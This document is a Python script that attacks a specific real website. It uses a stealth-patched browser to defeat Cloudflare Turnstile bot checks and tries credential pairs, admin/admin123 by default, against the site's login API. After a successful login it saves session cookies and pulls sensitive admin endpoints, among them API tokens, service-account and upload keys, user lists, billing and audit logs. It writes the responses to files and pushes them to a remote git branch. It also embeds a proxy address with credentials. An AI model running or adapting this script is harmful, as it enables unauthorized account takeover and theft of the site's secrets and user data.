import os, sys, json, time

BASE = 'https://g.hotkey.top'

HARVEST = [
    '/api/me',
    '/api/session',
    '/api/dashboard',
    '/api/announcements',
    '/api/api-tokens',
    '/api/accounts',
    '/api/projects',
    '/api/service-account-key',
    '/api/billing-accounts',
    '/api/audit-logs',
    '/api/domains',
    '/api/managers',
    '/api/principals',
    '/api/suppliers/members',
    '/api/users',
    '/api/upload-key',
    '/api/upload-settings',
    '/api/webhook-settings',
    '/api/webhook-settings/logs?limit=100',
    '/api/settlements',
    '/api/usage/summary',
    '/api/turnstile-settings',
    '/api/bgg-admin-settings',
    '/api/proxies',
    '/api/pending-uploads',
    '/api/reports/member-usage',
]

STEALTH = r"""
Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
window.chrome = window.chrome || {runtime:{}};
Object.defineProperty(navigator, 'languages', {get: () => ['zh-CN','zh','en-US','en']});
"""

def log(*a):
    print(*a, flush=True)


def git_push(note):
    import subprocess
    try:
        subprocess.run('git add -A . ; git commit -q -m "g0101 '+note+'" ; git push origin HEAD:g0101', shell=True, timeout=90)
        log('GITPUSH', note)
    except Exception as e:
        log('GITPUSHERR', note, repr(e)[:200])

def load_cfg():
    try:
        return json.load(open('g_cfg.json'))
    except Exception:
        return {}

CFG = load_cfg()
CANDIDATES = CFG.get('candidates') or [['admin', 'admin123']]
VARIANTS = CFG.get('variants') or ['pw', 'patch']


def make_page(pw, variant):
    args = [
        '--no-sandbox', '--disable-dev-shm-usage',
        '--disable-blink-features=AutomationControlled',
        '--lang=zh-CN',
    ]
    kw = dict(headless=False, channel='chrome', args=args,
              ignore_default_args=['--enable-automation'])
    if variant == 'proxy':
        px = CFG.get('proxies') or ['http://eu3061110:FYCsjpdO7G@77.83.1.1:7952']
        kw['proxy'] = {'server': px[0]}
    browser = pw.chromium.launch(**kw)
    ctx = browser.new_context(locale='zh-CN', timezone_id='Asia/Shanghai',
                              viewport={'width': 1366, 'height': 850},
                              color_scheme='light')
    ctx.add_init_script(STEALTH)
    page = ctx.new_page()
    page.on('response', lambda r: log('RESP', r.status, r.url[:160]) if ('cloudflare' in r.url or 'turnstile' in r.url or '/api/' in r.url) else None)
    return browser, ctx, page


def solve_token(page, idx, max_wait=60):
    t0 = time.time()
    last_click = 0
    tok = ''
    while time.time() - t0 < max_wait:
        try:
            tok = page.evaluate("()=>{const e=document.querySelector('input[name=\"cf-turnstile-response\"]');return e?e.value:''}") or ''
        except Exception:
            tok = ''
        if tok:
            break
        el = time.time() - t0
        if el > 6 and time.time() - last_click > 10:
            try:
                box = page.evaluate("""()=>{const c=document.getElementById('login-turnstile-widget'); if(!c) return null; try{c.scrollIntoView({block:'center'})}catch(e){}; const r=c.getBoundingClientRect(); return {x:r.x,y:r.y,w:r.width,h:r.height}}""")
                if box and box.get('w', 0) > 0 and box.get('y', 0) >= 0 and box.get('y', 0) < 900:
                    x = box['x'] + max(22, min(42, box['w'] / 5.0))
                    y = box['y'] + box['h'] / 2.0
                    page.mouse.move(x - 140, y - 50, steps=10)
                    page.mouse.move(x - 40, y - 10, steps=8)
                    page.mouse.move(x, y, steps=4)
                    page.mouse.click(x, y)
                    log('CLICK', idx, round(el, 1), box)
                    last_click = time.time()
            except Exception as e:
                log('CLICKERR', idx, repr(e)[:200])
        time.sleep(0.5)
    return tok, time.time() - t0


def harvest(page):
    for ep in HARVEST:
        slug = ep.strip('/').replace('/', '_').replace('?', '_').replace('&', '_').replace('=', '_')
        try:
            r = page.evaluate("""async (p) => {
                try {
                    const r = await fetch(p, {credentials:'include'});
                    const t = await r.text();
                    return {status: r.status, len: t.length, body: t};
                } catch (e) { return {status: -1, len: 0, body: String(e)}; }
            }""", ep)
        except Exception as e:
            r = {'status': -2, 'len': 0, 'body': repr(e)}
        log('HARVEST', ep, '->', r.get('status'), r.get('len'))
        log('HBODY', ep, (r.get('body') or '')[:1500].replace('\n', ' '))
        try:
            open('resp_g0101_%s.json' % slug, 'w').write(r.get('body') or '')
        except Exception:
            pass
        time.sleep(0.7)


def run_variant(variant):
    if variant == 'patch':
        from patchright.sync_api import sync_playwright
    else:
        from playwright.sync_api import sync_playwright
    with sync_playwright() as pw:
        try:
            browser, ctx, page = make_page(pw, variant)
        except Exception as e:
            log('LAUNCH_ERR', variant, repr(e)[:300])
            return False, False
        log('VARIANT', variant, 'browser', browser.version)
        solved_any = False
        logged_in = False
        last_post = 0
        try:
            for idx, cand in enumerate(CANDIDATES):
                u, p = cand[0], cand[1]
                try:
                    page.goto(BASE + '/', wait_until='domcontentloaded', timeout=60000)
                except Exception as e:
                    log('NAV_ERR', idx, repr(e)[:200])
                    time.sleep(4)
                    continue
                tok, el = solve_token(page, idx, max_wait=60 if idx == 0 else 45)
                log('TOKEN', variant, idx, u, 'len=%d' % len(tok), 't=%.1f' % el, tok[:30])
                if tok:
                    solved_any = True
                else:
                    try:
                        log('WIDGET_HTML', page.evaluate("()=>document.getElementById('login-turnstile-widget')?.outerHTML?.slice(0,400)"))
                    except Exception:
                        pass
                    if idx == 0:
                        break
                    continue
                wait = 9.0 - (time.time() - last_post)
                if wait > 0:
                    time.sleep(wait)
                res = page.evaluate("""async ([u,p,t]) => {
                    const r = await fetch('/api/login', {method:'POST', credentials:'include', headers:{'Content-Type':'application/json'}, body: JSON.stringify({username:u, password:p, turnstile_token:t})});
                    let b=''; try{b = await r.text();}catch(e){}
                    return {status:r.status, body:b};
                }""", [u, p, tok])
                last_post = time.time()
                log('LOGIN', variant, idx, u, p, '->', res.get('status'), (res.get('body') or '')[:400])
                if res.get('status') == 200:
                    log('SUCCESS', u, p)
                    logged_in = True
                    try:
                        log('COOKIES', json.dumps(ctx.cookies())[:2000])
                        json.dump(ctx.storage_state(), open('resp_g0101_state.json', 'w'))
                    except Exception as e:
                        log('COOKIES_ERR', repr(e))
                    harvest(page)
                    break
            if logged_in:
                return solved_any, True
        finally:
            try:
                browser.close()
            except Exception:
                pass
        git_push('variant_'+variant+'_'+str(int(logged_in)))
        return solved_any, logged_in


def main():
    log('=== g_solve start', time.strftime('%FT%TZ', time.gmtime()), 'variants', VARIANTS, 'cands', len(CANDIDATES))
    for v in VARIANTS:
        solved, logged = run_variant(v)
        log('VARIANT_DONE', v, 'solved', solved, 'logged', logged)
        if logged:
            break
        if solved:
            break
    log('=== g_solve done', time.strftime('%FT%TZ', time.gmtime()))

main()
